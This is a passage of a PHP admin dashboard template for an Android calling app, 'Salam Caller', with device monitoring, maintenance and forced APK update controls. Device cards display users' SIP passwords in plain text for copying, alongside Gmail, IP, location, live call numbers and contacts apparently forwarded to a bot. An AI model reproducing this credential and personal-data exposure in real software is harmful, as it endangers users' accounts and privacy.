                            <button class="btn btn-amber btn-sm" type="submit"><?= icon_svg('trash', 13) ?> Clean <?= $hiddenDuplicatesCount ?> Duplicates</button>
                        </form>
                    <?php endif; ?>
                    <input type="text" id="devicesSearchInput" placeholder="Search model, ID, SIP, IP..." oninput="filterDevices()" style="width:210px; margin-bottom:0; padding:7px 12px; font-size:12.5px;">
                    <div class="seg-group">
                        <button type="button" class="seg-btn active" onclick="filterDevices('all', this)">All (<span id="devFilterAllCnt"><?= $totalDevices ?></span>)</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('online', this)">Online (<span id="devFilterOnlineCnt"><?= $onlineDevices ?></span>)</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('offline', this)">Offline (<span id="devFilterOfflineCnt"><?= $offlineDevices ?></span>)</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('sip_yes', this)">SIP Logged In (<span id="devFilterSipYesCnt"><?= $sipLoggedInDevicesCount ?></span>)</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('sip_no', this)">No SIP Login (<span id="devFilterSipNoCnt"><?= $noSipDevicesCount ?></span>)</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('incall', this)">In Call (<span id="devFilterInCallCnt"><?= $liveActiveCalls ?></span>)</button>
                    </div>
                    <div class="seg-group">
                        <button type="button" id="devViewGridBtn" class="seg-btn active" onclick="setSectionView('devices', 'grid')"><?= icon_svg('grid', 13) ?> Grid</button>
                        <button type="button" id="devViewTableBtn" class="seg-btn" onclick="setSectionView('devices', 'table')"><?= icon_svg('list', 13) ?> Table</button>
                    </div>
                </div>
            </div>
            <div class="bn-note bn-emerald">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>লাইভ ডিভাইস মনিটর:</strong> এই মুহূর্তে কারা <b>Online / Offline</b>, কারা <b>SIP লগইন</b> করেছে এবং কে <b>কল-এ (In Call)</b> আছে তা রিয়েল-টাইমে দেখুন। যেকোনো ডিভাইস কার্ড থেকে ইউজারকে <b>Block/Unblock</b>, <b>Live Chat</b> ওপেন বা <b>Clean Duplicates</b> দিয়ে ডুপ্লিকেট রেকর্ড মুছতে পারবেন।</div>
            </div>

            <?php if (empty($devices)): ?>
                <div class="card" style="text-align:center; padding:32px; color:var(--muted);">
                    No devices registered yet. Devices appear automatically after opening Salam Caller.
                </div>
            <?php else: ?>
                <div id="devicesGridView" class="devices-grid">
                    <?php foreach ($devices as $d):
                        $devId = (string)$d['device_id'];
                        $online = ((int)$d['is_online'] === 1) && ((int)$d['last_seen_at'] >= $cutoff);
                        $inCall = $online && ((int)$d['active_call'] === 1);
                        $isBlocked = ((int)($d['is_blocked'] ?? 0) === 1);
                        $hasSip = trim((string)($d['sip_username'] ?? '')) !== '' || !empty($devicesInspectorData[$devId]['sip_accounts']);
                        $statusKey = ($inCall ? 'online incall' : ($online ? 'online' : 'offline')) . ($hasSip ? ' sip_yes' : ' sip_no');
                        $contactTotal = (int)($d['contacts_count'] ?? 0);
                        $lastCallLabel = trim((string)($d['last_call_number'] ?? ''));
                        $lastDir = trim((string)($d['last_call_direction'] ?? ''));
                        $lastDur = trim((string)($d['last_call_duration'] ?? ''));
                        $lastTime = trim((string)($d['last_call_time'] ?? ''));
                        $devSearchHay = strtolower('#' . $d['device_serial'] . ' ' . $d['device_model'] . ' ' . $devId . ' ' . $d['sip_username'] . ' ' . ($d['sip_display_name'] ?? '') . ' ' . $d['sip_server'] . ' ' . ($d['ip_address'] ?? '') . ' ' . ($d['network_info'] ?? ''));
                    ?>
                        <div class="card device-card" data-device-status="<?= $statusKey ?>" data-search="<?= h($devSearchHay) ?>" style="display:flex; flex-direction:column; gap:12px;">
                            <div class="card-head" style="margin-bottom:0;">
                                <div class="card-title-wrap">
                                    <span class="icon-badge" style="--c: <?= $inCall ? 'var(--crimson)' : ($online ? 'var(--emerald)' : '#64748b') ?>;">
                                        <?= icon_svg('devices', 20) ?>
                                    </span>
                                    <div>
                                        <h2>#<?= (int)$d['device_serial'] ?> • <?= h((string)$d['device_model'] ?: 'Android Device') ?></h2>
                                        <small>Apps Version: v<?= h((string)$d['app_version'] ?: '4.0') ?> • Android <?= h((string)$d['android_version'] ?: '?') ?></small>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                    <span class="pill <?= $online ? 'pill-green' : 'pill-gray' ?>">
                                        <span class="dot <?= $online ? 'dot-green' : 'dot-gray' ?>"></span>
                                        <?= $online ? 'Online' : 'Offline' ?>
                                    </span>
                                    <?php if ($inCall): ?>
                                        <span class="pill pill-red"><span class="dot dot-red"></span> Active Call</span>
                                    <?php endif; ?>
                                    <?php if ($isBlocked): ?>
                                        <span class="pill pill-amber">Paused</span>
                                    <?php endif; ?>
                                </div>
                            </div>

                            <div class="info-tile-grid">
                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('shield', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Device ID</div>
                                        <div class="info-val mono" title="<?= h($devId) ?>"><?= h($devId) ?></div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyText(<?= h((string)json_encode($devId)) ?>, this)">Copy</button>
                                </div>

                                <?php $cardSipPass = (string)($devicesInspectorData[$devId]['sip_password'] ?? ($d['sip_password'] ?? '')); ?>
                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP profile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Active SIP Handle</div>
                                        <div class="info-val mono" data-dev-sip="<?= h($devId) ?>" title="<?= h((string)$d['sip_username']) ?>">
                                            <?= h((string)($d['sip_username'] ?: 'Not configured')) ?>
                                        </div>
                                    </div>
                                    <?php if (!empty($d['sip_username'])): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode((string)$d['sip_username'])) ?>, 'SIP Handle', this)" title="Copy SIP Handle"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP password">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('lock', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Login Password</div>
                                        <div class="info-val mono" data-dev-pass="<?= h($devId) ?>" title="<?= h($cardSipPass) ?>">
                                            <?= h($cardSipPass !== '' ? $cardSipPass : 'Not saved') ?>
                                        </div>
                                    </div>
                                    <?php if ($cardSipPass !== ''): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode($cardSipPass)) ?>, 'SIP Password', this)" title="Copy SIP Password"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to inspect balance">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wallet', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Balance</div>
                                        <div class="info-val" data-dev-bal="<?= h($devId) ?>"><?= h((string)($d['sip_balance'] ?: '—')) ?></div>
                                    </div>
                                    <?php if (!empty($d['sip_balance']) && $d['sip_balance'] !== '—'): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode((string)$d['sip_balance'])) ?>, 'SIP Balance', this)" title="Copy Balance"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Total Active Call</div>
                                        <div class="info-val">
                                            <?= $inCall ? '1 Live' : '0 Live' ?> • <?= (int)($d['total_connected_calls'] ?? 0) ?> Total
                                        </div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('phone-off', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Total Failed Call</div>
                                        <div class="info-val"><?= (int)($d['total_failed_calls'] ?? 0) ?> Failed</div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--gmail);"><?= icon_svg('mail', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Gmail</div>
                                        <div class="info-val" title="<?= h((string)($d['gmail'] ?? '')) ?>"><?= h((string)($d['gmail'] ?: 'Not linked')) ?></div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('contacts', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Contacts (.txt JSON)</div>
                                        <div class="info-val"><?= $contactTotal ?> Contacts → Bot</div>
                                    </div>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wifi', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Network (WiFi Speed Hz / Mobile SIM 4G/5G)</div>
                                        <div class="info-val" title="<?= h((string)($d['network_info'] ?? '')) ?>">
                                            <?= h((string)($d['network_info'] ?: 'Unknown Network')) ?>
                                        </div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode((string)($d['network_info'] ?: 'Unknown Network'))) ?>, 'Network Info', this)" title="Copy Network Info"><?= icon_svg('copy', 13) ?></button>
                                </div>

                                <?php $devIns = $devicesInspectorData[$devId] ?? compute_device_session_stats($d, $now, $cutoff); ?>
                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('clock', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl"><?= $online ? 'Session Started (BD)' : 'Last Offline (BD)' ?></div>
                                        <div class="info-val" data-dev-bdtime="<?= h($devId) ?>">
                                            <?= h($online ? (string)$devIns['bd_session_start_human'] : (string)$devIns['bd_last_offline_human']) ?>
                                        </div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: <?= $online ? 'var(--emerald)' : '#64748b' ?>;"><?= icon_svg('activity', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Active Session / Total Used</div>
                                        <div class="info-val" data-dev-duration="<?= h($devId) ?>" style="color:<?= $online ? 'var(--emerald)' : 'var(--text)' ?>;">
                                            <?php if ($online): ?>
                                                <span data-live-duration="<?= (int)$devIns['session_started_at'] ?>"><?= h((string)$devIns['current_session_human']) ?></span> • Total <?= h((string)$devIns['total_online_human']) ?>
                                            <?php else: ?>
                                                Total Used: <?= h((string)$devIns['total_online_human']) ?>
                                            <?php endif; ?>
                                        </div>
                                    </div>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('globe', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Country Timezone (Auto) &amp; Local Clock</div>
                                        <div class="info-val" data-dev-tz="<?= h($devId) ?>" data-live-tz="<?= h((string)$devIns['device_timezone']) ?>">
                                            <?= h((string)$devIns['device_timezone']) ?> (<?= h((string)$devIns['device_tz_offset_label']) ?>) • <?= h((string)$devIns['device_local_now_human']) ?>
                                        </div>
                                    </div>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cobalt);"><?= icon_svg('clock', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Last Activity &amp; Location</div>
                                        <?php if ($inCall): ?>
                                            <div class="info-val" style="color:var(--crimson);">
                                                LIVE <?= h((string)($d['active_call_channel'] ?: 'Call')) ?>: <?= h((string)($d['active_call_number'] ?: 'In Call')) ?>
                                            </div>
                                        <?php elseif ($lastCallLabel !== ''): ?>
                                            <div class="info-val" title="<?= h("{$lastDir} {$lastCallLabel} • {$lastDur} • {$lastTime}") ?>">
                                                <?= h($lastDir ?: 'Call') ?>: <?= h($lastCallLabel) ?> • <?= h($lastDur ?: '00:00') ?> • <?= h($lastTime) ?>
                                            </div>
                                        <?php else: ?>
                                            <div class="info-val" style="color:var(--muted);">BD: <?= h((string)$devIns['bd_last_seen_human']) ?> • <?= h((string)($d['location_text'] ?: 'No GPS')) ?></div>
                                        <?php endif; ?>
                                    </div>
                                </div>
                            </div>

                            <div style="display:flex; flex-wrap:wrap; gap:8px; margin-top:auto;">
                                <button type="button" class="btn btn-primary btn-sm" style="flex:1 1 100%; justify-content:center;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)">
                                    <?= icon_svg('eye', 14) ?> View &amp; Copy SIP Details
                                </button>
                                <button type="button" class="btn btn-soft btn-sm" style="flex:1;" onclick="openLiveChatWithDevice(<?= h((string)json_encode($devId)) ?>)">
                                    <?= icon_svg('message', 14) ?> Private Chat
                                </button>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="toggle_device_block">
                                    <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                    <input type="hidden" name="block_state" value="<?= $isBlocked ? '0' : '1' ?>">
                                    <button type="submit" class="btn btn-sm <?= $isBlocked ? 'btn-green' : 'btn-amber' ?>">
                                        <?= icon_svg('lock', 13) ?> <?= $isBlocked ? 'Unblock' : 'Pause' ?>
                                    </button>
                                </form>
                                <form method="post" style="margin:0;" onsubmit="return confirm('Delete this device permanently?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="delete_device">
                                    <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                    <button type="submit" class="btn btn-red btn-sm">
                                        <?= icon_svg('trash', 13) ?> Delete
                                    </button>
                                </form>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>

                <!-- Optional Devices Table View -->
                <div id="devicesTableView" class="card hidden">
                    <div class="table-wrap">
                        <table>
                            <thead>
                                <tr>
                                    <th>Serial</th>
                                    <th>Device Name</th>
                                    <th>Device ID</th>
                                    <th>SIP Handle</th>
                                    <th>SIP Password</th>
                                    <th>SIP Balance</th>
                                    <th>Active / Failed</th>
                                    <th>Network</th>
                                    <th>Status</th>
                                    <th>Apps Ver</th>
                                    <th>Contacts</th>
                                    <th>Actions</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($devices as $d):
                                    $devId = (string)$d['device_id'];
                                    $tblSipPass = (string)($devicesInspectorData[$devId]['sip_password'] ?? ($d['sip_password'] ?? ''));
                                    $online = ((int)$d['is_online'] === 1) && ((int)$d['last_seen_at'] >= $cutoff);
                                    $inCall = $online && ((int)$d['active_call'] === 1);
                                    $contactTotal = (int)($d['contacts_count'] ?? 0);
                                    $tblHasSip = trim((string)($d['sip_username'] ?? '')) !== '' || !empty($devicesInspectorData[$devId]['sip_accounts']);
                                    $tblStatusKey = ($inCall ? 'online incall' : ($online ? 'online' : 'offline')) . ($tblHasSip ? ' sip_yes' : ' sip_no');
                                    $tblSearchHay = strtolower('#' . $d['device_serial'] . ' ' . $d['device_model'] . ' ' . $devId . ' ' . $d['sip_username'] . ' ' . ($d['sip_display_name'] ?? '') . ' ' . $d['sip_server'] . ' ' . ($d['ip_address'] ?? '') . ' ' . ($d['network_info'] ?? ''));
                                ?>
                                    <tr data-device-status="<?= $tblStatusKey ?>" data-search="<?= h($tblSearchHay) ?>">
                                        <td><strong>#<?= (int)$d['device_serial'] ?></strong></td>
                                        <td><?= h((string)($d['device_model'] ?: 'Android')) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode($devId)) ?>, 'Device ID', this)" title="Click to copy Device ID"><?= h($devId) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP profile"><?= h((string)($d['sip_username'] ?: '—')) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode($tblSipPass)) ?>, 'SIP Password', this)" title="Click to copy SIP Password"><?= h($tblSipPass !== '' ? $tblSipPass : '—') ?></td>
                                        <td style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view balance"><?= h((string)($d['sip_balance'] ?: '—')) ?></td>
                                        <td><?= $inCall ? 'LIVE' : (int)($d['total_connected_calls'] ?? 0) ?> / <?= (int)($d['total_failed_calls'] ?? 0) ?></td>
                                        <td style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode((string)($d['network_info'] ?: '—'))) ?>, 'Network Info', this)" title="Click to copy Network Info"><?= h((string)($d['network_info'] ?: '—')) ?></td>
                                        <td><span class="pill <?= $online ? 'pill-green' : 'pill-gray' ?>"><?= $online ? 'Online' : 'Offline' ?></span></td>
                                        <td>v<?= h((string)($d['app_version'] ?: '4.0')) ?></td>
                                        <td><?= $contactTotal ?> → Bot</td>
                                        <td>
                                            <button type="button" class="btn btn-primary btn-sm" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)"><?= icon_svg('eye', 13) ?> View</button>
                                            <button type="button" class="btn btn-soft btn-sm" onclick="openLiveChatWithDevice(<?= h((string)json_encode($devId)) ?>)"><?= icon_svg('message', 13) ?> Chat</button>
                                            <form method="post" style="margin:0; display:inline;" onsubmit="return confirm('Delete this device permanently?');">
                                                <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                                <input type="hidden" name="act" value="delete_device">
                                                <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                                <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Delete</button>
                                            </form>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                </div>
            <?php endif; ?>
        </section>

        <!-- Maintenance & App Update Controls -->
        <section id="controls" class="module-sec hidden" data-sec="controls" data-title="Maintenance &amp; App Update">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 16) ?></span>
                    <span>Maintenance &amp; App Update Control</span>
                </h2>
            </div>
            <div class="bn-note bn-amber">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>মেইনটেন্যান্স ও অ্যাপ আপডেট:</strong> বাম পাশের <b>Maintenance Control</b> চালু করলে ইউজার অ্যাপে সতর্কতা ব্যানার দেখাবে (<em>Lock App Screen</em> অন করলে পুরো অ্যাপ সাময়িক লক হবে)। ডান পাশের <b>App Update Control</b> চালু করে নতুন <b>Version Code</b> ও <b>APK ডাউনলোড লিংক</b> দিলে ইউজার অ্যাপে বিরক্তিকর ফুল-স্ক্রিন পপআপের বদলে <b>উপরের বারে আপডেট আইকন ও স্ট্যাটাস বারে নোটিফিকেশন</b> দেখাবে — যার ইচ্ছা সে ট্যাপ করে আপডেট দিবে।</div>
            </div>

            <div class="grid-2">
                <!-- Maintenance Control Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--amber);"><?= icon_svg('wrench', 20) ?></span>
                            <div>
                                <h2>Maintenance Control</h2>
                                <small>Push live banner or lock screen + timer</small>
                            </div>
                        </div>
                        <span class="pill <?= $maintEnabled ? 'pill-amber' : 'pill-gray' ?>"><?= $maintEnabled ? 'LIVE ON' : 'OFF' ?></span>
                    </div>

                    <?php if ($maintUntilTs > 0): ?>
                        <div class="mini-countdown" data-countdown-ts="<?= $maintUntilTs ?>">
                            <div style="font-size:11px; font-weight:800; color:var(--amber);">ACTIVE MAINTENANCE COUNTDOWN</div>
                            <div class="mini-cd-grid">
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-d">00</div><div class="mini-cd-lbl">DAYS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-h">00</div><div class="mini-cd-lbl">HRS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-m">00</div><div class="mini-cd-lbl">MIN</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-s">00</div><div class="mini-cd-lbl">SEC</div></div>
                            </div>
                        </div>
                    <?php endif; ?>

                    <form method="post" enctype="multipart/form-data">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_maintenance">
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 15) ?></span>
                                <span>Turn Maintenance ON</span>
                            </span>
                            <input type="checkbox" name="maintenance_enabled" value="1" <?= $maintEnabled ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('lock', 15) ?></span>
                                <span>Lock App Screen (Blocking Mode)</span>
                            </span>
                            <input type="checkbox" name="maintenance_blocking" value="1" <?= $maintBlocking ? 'checked' : '' ?>>
                        </label>
                        <label>Title</label>
                        <input type="text" name="maintenance_title" value="<?= h($maintTitle) ?>" required>
                        <label>Message</label>
                        <textarea name="maintenance_message"><?= h($maintMsg) ?></textarea>
                        <label>Banner Image URL (Optional — JPG/PNG/WEBP)</label>
                        <input type="url" name="maintenance_image_url" value="<?= h($maintImageUrl) ?>" placeholder="https://salam864.shop/.../banner.png">
                        <label>Or Upload Maintenance Image (Max 5 MB)</label>
                        <input type="file" name="maintenance_image_file" accept=".jpg,.jpeg,.png,.webp,image/jpeg,image/png,image/webp">
                        <?php if ($maintImageUrl !== ''): ?>
                            <div style="margin:6px 0 10px; padding:8px; background:var(--surface-soft); border:1px solid var(--border); border-radius:12px;">
                                <img src="<?= h($maintImageUrl) ?>" alt="Maintenance banner" style="width:100%; max-height:140px; object-fit:cover; border-radius:8px;">
                                <label style="display:flex; align-items:center; gap:6px; margin:6px 0 0; font-size:11.5px; color:var(--crimson); cursor:pointer;">
                                    <input type="checkbox" name="remove_maintenance_image" value="1" style="width:auto; margin:0;">
                                    <span>Remove current banner image</span>
                                </label>
                            </div>
                        <?php endif; ?>
                        <label>Live Countdown End Date &amp; Time</label>
                        <input id="maintUntilInput" type="datetime-local" name="maintenance_until_dt" value="<?= h($maintUntilInput) ?>">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 15)">+15m</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 30)">+30m</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 60)">+1h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 180)">+3h</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('maintUntilInput').value=''">Clear</button>
                        </div>
                        <label>Text ETA Label (Optional)</label>
                        <input type="text" name="maintenance_eta" value="<?= h($maintEta) ?>" placeholder="e.g. 30 minutes">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('wrench', 15) ?> Save Maintenance</button>
                    </form>
                </div>

                <!-- App Update Control Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('download', 20) ?></span>
                            <div>
                                <h2>App Update Control (In-App Direct APK)</h2>
                                <small>Install directly inside app — zero uninstall, SIP accounts stay logged in</small>
                            </div>
                        </div>
                        <span class="pill <?= $updEnabled ? 'pill-green' : 'pill-gray' ?>"><?= $updEnabled ? 'LIVE ON' : 'OFF' ?></span>
                    </div>

                    <?php if ($updUntilTs > 0): ?>
                        <div class="mini-countdown" data-countdown-ts="<?= $updUntilTs ?>">
                            <div style="font-size:11px; font-weight:800; color:var(--emerald);">UPDATE COUNTDOWN TIMER</div>
                            <div class="mini-cd-grid">
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-d">00</div><div class="mini-cd-lbl">DAYS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-h">00</div><div class="mini-cd-lbl">HRS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-m">00</div><div class="mini-cd-lbl">MIN</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-s">00</div><div class="mini-cd-lbl">SEC</div></div>
                            </div>
                        </div>
                    <?php endif; ?>

                    <form method="post" enctype="multipart/form-data">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_update">
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('download', 15) ?></span>
                                <span>Turn App Update Notice ON</span>
                            </span>
                            <input type="checkbox" name="update_enabled" value="1" <?= $updEnabled ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('shield', 15) ?></span>
                                <span>Force Update (Mandatory)</span>
                            </span>
                            <input type="checkbox" name="update_force" value="1" <?= $updForce ? 'checked' : '' ?>>
                        </label>
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Version Code (Must be &gt; current)</label>
                                <input type="number" name="update_version_code" min="1" value="<?= h($updCode) ?>">
                            </div>
                            <div>
                                <label>Version Name</label>
                                <input type="text" name="update_version_name" value="<?= h($updName) ?>" placeholder="e.g. 4.2">
                            </div>
                        </div>
                        <label>Upload Direct .APK File (Optional — Auto-creates direct download link)</label>
                        <input type="file" name="update_apk_file" accept=".apk,application/vnd.android.package-archive">
                        <div class="bn-hint"><b>আনইনস্টল ছাড়া ইন-অ্যাপ আপডেটের শর্ত:</b> নতুন APK সবসময় <b>একই keystore/signing key</b> দিয়ে বিল্ড করতে হবে এবং <b>Version Code আগের চেয়ে বড়</b> (যেমন v4.2 = code 6, পরের ভার্সন = code 7) দিতে হবে। এতে ইউজারের SIP অ্যাকাউন্ট লগআউট হবে না এবং অ্যাপ ব্রাউজারে না গিয়ে ভেতরেই ডাউনলোড ও ইনস্টল হবে!</div>
                        <label>Or Direct APK Download URL (cPanel / GitHub / Drive / Dropbox / MediaFire)</label>
                        <input type="url" name="update_download_url" value="<?= h($updUrl) ?>" placeholder="https://salam864.shop/Salam_Caller/api.php?action=download_apk&file=...">
                        <label>Update Banner Image URL (Optional)</label>
                        <input type="url" name="update_image_url" value="<?= h($updImageUrl) ?>" placeholder="https://salam864.shop/.../update_banner.png">
                        <label>Or Upload Update Banner Image (Max 5 MB)</label>
                        <input type="file" name="update_image_file" accept=".jpg,.jpeg,.png,.webp,image/jpeg,image/png,image/webp">
                        <?php if ($updImageUrl !== ''): ?>
                            <div style="margin:6px 0 10px; padding:8px; background:var(--surface-soft); border:1px solid var(--border); border-radius:12px;">
                                <img src="<?= h($updImageUrl) ?>" alt="Update banner" style="width:100%; max-height:140px; object-fit:cover; border-radius:8px;">
                                <label style="display:flex; align-items:center; gap:6px; margin:6px 0 0; font-size:11.5px; color:var(--crimson); cursor:pointer;">
                                    <input type="checkbox" name="remove_update_image" value="1" style="width:auto; margin:0;">
                                    <span>Remove update banner image</span>
                                </label>
                            </div>
                        <?php endif; ?>
                        <label>Countdown Date &amp; Time (Optional)</label>
                        <input id="updUntilInput" type="datetime-local" name="update_until_dt" value="<?= h($updUntilInput) ?>">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 60)">+1h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 1440)">+24h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 4320)">+3d</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('updUntilInput').value=''">Clear</button>
                        </div>
                        <label>Title &amp; What's New</label>
                        <input type="text" name="update_title" value="<?= h($updTitle) ?>">
                        <textarea name="update_message"><?= h($updMsg) ?></textarea>
                        <button class="btn btn-green" type="submit" style="width:100%;"><?= icon_svg('download', 15) ?> Save Update Settings</button>
                    </form>
                </div>
            </div>
        </section>

        <!-- Dedicated Module: Admin Message & Notification Bell Broadcast with Live Preview -->
        <section id="notifications" class="module-sec hidden" data-sec="notifications" data-title="Admin Message &amp; Notification Bell">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('bell', 16) ?></span>
                    <span>Admin Message Broadcast &amp; Notification Bell</span>
                    <span class="pill pill-blue"><?= count($notifHistoryRows) ?> Messages</span>
                </h2>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
